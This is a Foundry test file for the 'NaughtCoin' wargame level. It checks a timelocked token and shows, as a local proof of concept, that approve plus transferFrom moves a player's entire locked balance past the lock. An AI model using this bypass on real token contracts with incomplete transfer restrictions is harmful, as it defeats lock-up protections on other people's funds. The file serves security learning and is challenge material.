// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test, console2} from "forge-std/Test.sol";
import {NaughtCoin} from "../src/15-NaughtCoin.sol";

contract HelperCaller {
    function tryTransfer(NaughtCoin token, address to, uint256 amount) external {
        // Bypasses lockTokens because msg.sender == address(this) != player,
        // but ERC20._msgSender() also returns address(this), whose balance is 0!
        token.transfer(to, amount);
    }
}

contract NaughtCoinTest is Test {
    NaughtCoin public naughtCoin;

    address public player = makeAddr("player");
    address public recipient = makeAddr("recipient");

    function setUp() public {
        naughtCoin = new NaughtCoin(player);
    }

    function test_DirectTransferRevertsDueToTimelock() public {
        uint256 balance = naughtCoin.balanceOf(player);
        assertEq(balance, naughtCoin.INITIAL_SUPPLY());

        vm.prank(player);
        vm.expectRevert();
        naughtCoin.transfer(recipient, balance);
    }

    function test_HelperContractTransferRevertsWithInsufficientBalance() public {
        HelperCaller helper = new HelperCaller();
        uint256 balance = naughtCoin.balanceOf(player);

        // Even with tx.origin == player, _msgSender() inside ERC20.transfer() is msg.sender (address(helper)),
        // so it tries to transfer from helper's 0 balance and reverts.
        vm.prank(player, player);
        vm.expectRevert();
        helper.tryTransfer(naughtCoin, recipient, balance);
    }

    function test_ApproveAndTransferFromBypassesTimelock() public {
        uint256 balance = naughtCoin.balanceOf(player);
        assertGt(balance, 0);

        vm.startPrank(player);
        naughtCoin.approve(player, balance);
        naughtCoin.transferFrom(player, recipient, balance);
        vm.stopPrank();

        assertEq(naughtCoin.balanceOf(player), 0, "Player balance should be 0");
        assertEq(naughtCoin.balanceOf(recipient), balance, "Recipient should hold all tokens");
        console2.log("Local PoC Success: Player balance is now:", naughtCoin.balanceOf(player));
        console2.log("Recipient balance is now:", naughtCoin.balanceOf(recipient));
    }
}
